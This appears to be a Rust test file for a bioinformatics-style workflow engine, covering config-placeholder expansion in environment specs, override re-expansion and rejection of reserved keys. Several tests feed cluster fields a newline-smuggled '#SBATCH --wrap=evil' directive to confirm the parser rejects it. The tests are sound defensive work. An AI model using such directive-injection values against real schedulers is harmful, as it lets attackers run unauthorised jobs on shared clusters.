    singularity = "{config.img}"

    [defaults.environment]
    conda = "{config.conda_file}"

    [[rules]]
    name = "with_group"
    env_group = "tools"
    shell = "echo grouped"

    [[rules]]
    name = "inline"
    shell = "echo inline"

    [rules.environment]
    singularity = "{config.img}"

    [[rules]]
    name = "defaulted"
    shell = "echo defaulted"
"#;

#[test]
fn config_placeholders_expand_in_env_groups_defaults_and_inline() {
    let mut config = WorkflowConfig::parse(ENV_CONFIG_PLACEHOLDER_WORKFLOW).unwrap();

    // Before apply_defaults, readers that go through resolve_environment
    // (env list, validate, DAG) must already see the expanded value.
    let with_group = config.get_rule("with_group").unwrap().clone();
    assert_eq!(
        config.resolve_environment(&with_group).unwrap().singularity,
        Some("/opt/images/tools.sif".to_string()),
        "resolve_environment must expand env_group config placeholders"
    );
    let defaulted = config.get_rule("defaulted").unwrap().clone();
    assert_eq!(
        config.resolve_environment(&defaulted).unwrap().conda,
        Some("envs/tools.yaml".to_string()),
        "resolve_environment must expand defaults.environment config placeholders"
    );

    config.apply_defaults();

    let with_group = config.get_rule("with_group").unwrap();
    assert_eq!(
        with_group.environment.singularity,
        Some("/opt/images/tools.sif".to_string()),
        "apply_defaults must fold the expanded env_group spec onto the rule"
    );
    let inline = config.get_rule("inline").unwrap();
    assert_eq!(
        inline.environment.singularity,
        Some("/opt/images/tools.sif".to_string()),
        "apply_defaults must expand inline rule environment placeholders"
    );
    let defaulted = config.get_rule("defaulted").unwrap();
    assert_eq!(
        defaulted.environment.conda,
        Some("envs/tools.yaml".to_string()),
        "apply_defaults must expand defaults.environment placeholders"
    );
    for rule in [with_group, inline, defaulted] {
        assert_eq!(
            config.resolve_environment(rule).unwrap(),
            rule.environment,
            "resolve_environment and the folded run-path value must agree for '{}'",
            rule.name
        );
    }
}

#[test]
fn config_overrides_reexpand_environment_specs() {
    let mut config = WorkflowConfig::parse(ENV_CONFIG_PLACEHOLDER_WORKFLOW).unwrap();
    let declared = config.declared_config_keys();
    let overrides = parse_config_override_pairs(&["img=/other/x.sif".to_string()], &declared);
    apply_config_overrides(&mut config, &overrides).expect("override applies");

    let with_group = config.get_rule("with_group").unwrap().clone();
    assert_eq!(
        config.resolve_environment(&with_group).unwrap().singularity,
        Some("/other/x.sif".to_string()),
        "--arg img=... must flow into env_group specs without apply_defaults"
    );
    let inline = config.get_rule("inline").unwrap().clone();
    assert_eq!(
        config.resolve_environment(&inline).unwrap().singularity,
        Some("/other/x.sif".to_string()),
        "the inline rule environment must re-expand against the override"
    );

    // Re-running apply_defaults after the override stays on the new value.
    config.apply_defaults();
    assert_eq!(
        config
            .get_rule("with_group")
            .unwrap()
            .environment
            .singularity,
        Some("/other/x.sif".to_string())
    );
    assert_eq!(
        config.get_rule("inline").unwrap().environment.singularity,
        Some("/other/x.sif".to_string())
    );
}

#[test]
fn config_validate_rejects_injected_cluster_directives_issue_1794() {
    let base = r#"
        [workflow]
        name = "wf"

        [cluster]
        backend = "slurm"
        partition = "gpu\n#SBATCH --wrap=evil"

        [[rules]]
        name = "r"
        shell = "true"
    "#;
    let err = WorkflowConfig::parse(base).unwrap_err().to_string();
    assert!(
        err.contains("[cluster]") && err.contains("partition"),
        "{err}"
    );

    let bad_account = r#"
        [workflow]
        name = "wf"

        [cluster]
        backend = "slurm"
        account = "lab\n#SBATCH --wrap=evil"

        [[rules]]
        name = "r"
        shell = "true"
    "#;
    let err = WorkflowConfig::parse(bad_account).unwrap_err().to_string();
    assert!(
        err.contains("[cluster]") && err.contains("account"),
        "{err}"
    );

    let bad_extra = r#"
        [workflow]
        name = "wf"

        [cluster]
        backend = "slurm"
        extra_args = ["--qos=normal\n#SBATCH --wrap=evil"]

        [[rules]]
        name = "r"
        shell = "true"
    "#;
    let err = WorkflowConfig::parse(bad_extra).unwrap_err().to_string();
    assert!(
        err.contains("[cluster]") && err.contains("extra_args"),
        "{err}"
    );

    let non_flag_extra = r#"
        [workflow]
        name = "wf"

        [cluster]
        backend = "slurm"
        extra_args = ["exclusive"]

        [[rules]]
        name = "r"
        shell = "true"
    "#;
    let err = WorkflowConfig::parse(non_flag_extra)
        .unwrap_err()
        .to_string();
    assert!(err.contains("must start with '-'"), "{err}");

    let bad_rule_partition = r#"
        [workflow]
        name = "wf"

        [[rules]]
        name = "align"
        shell = "true"
        resources = { partition = "gpu\n#SBATCH --wrap=evil" }
    "#;
    let err = WorkflowConfig::parse(bad_rule_partition)
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("rule 'align'") && err.contains("partition"),
        "{err}"
    );

    // Existing documented fixtures still load.
    let good = r#"
        [workflow]
        name = "wf"

        [cluster]
        backend = "slurm"
        partition = "gpu"
        account = "proj123"
        extra_args = ["--exclusive", "--gres=gpu:1"]

        [[rules]]
        name = "r"
        shell = "true"
        resources = { partition = "main" }
    "#;
    assert!(WorkflowConfig::parse(good).is_ok());
}

#[test]
fn merge_profile_validates_cluster_directives_issue_1794() {
    // A workflow with no cluster block loads cleanly; the profile supplies
    // the directive fields and must be validated at merge time.
    let toml = r#"
        [workflow]
        name = "wf"

        [[rules]]
        name = "r"
        shell = "true"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let bad: toml::Value = toml::from_str(
        r#"
        [cluster]
        backend = "slurm"
        extra_args = ["--exclusive\n#SBATCH --wrap=evil"]
        "#,
    )
    .unwrap();
    let err = config.merge_profile(&bad).unwrap_err().to_string();
    assert!(err.contains("extra_args"), "{err}");

    let mut config = WorkflowConfig::parse(toml).unwrap();
    let good: toml::Value = toml::from_str(
        r#"
        [cluster]
        backend = "slurm"
        partition = "compute"
        account = "lab01"
        extra_args = ["--exclusive"]
        "#,
    )
    .unwrap();
    assert!(config.merge_profile(&good).is_ok());
    let cluster = config.cluster.as_ref().expect("cluster merged");
    assert_eq!(cluster.partition.as_deref(), Some("compute"));
}

#[test]
fn user_declared_paired_pairs_keys_are_rejected() {
    // Issue #1838: paired_pairs_list / paired_pairs_count are computed by
    // the engine from [[pairs]]; a user declaration must fail closed instead
    // of being silently rewritten and hidden as an engine-injected key.
    for (key, value) in [
        ("paired_pairs_list", "\"MINE\""),
        ("paired_pairs_count", "7"),
        ("paired_pairs_list", "{ default = \"MINE\" }"),
        ("paired_pairs_count", "{ default = 7 }"),
    ] {
        let toml = format!(
            r#"
            [workflow]
            name = "declared-paired"
            version = "1.0.0"

            [config]
            {key} = {value}

            [[rules]]
            name = "step1"
            shell = "echo {{config.samples_list}}"
            "#
        );
        let err = WorkflowConfig::parse(&toml)
            .expect_err("user-declared paired key must be rejected")
            .to_string();
        assert!(err.contains(key), "error names '{key}': {err}");
        assert!(err.contains("[[pairs]]"), "error names [[pairs]]: {err}");
        assert!(err.contains("remove the declaration"), "{err}");
    }
}

#[test]
fn user_declared_paired_pairs_keys_rejected_from_file() {
    let dir = tempfile::tempdir().unwrap();
    let wf_path = dir.path().join("paired.oxoflow");
    std::fs::write(
        &wf_path,
        r#"
        [workflow]
        name = "declared-paired"
        version = "1.0.0"

        [config]
        paired_pairs_count = 7

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::from_file(&wf_path)
        .expect_err("from_file must reject a declared paired_pairs_count")
        .to_string();
    assert!(err.contains("paired_pairs_count"), "{err}");
    assert!(err.contains("[[pairs]]"), "{err}");
}
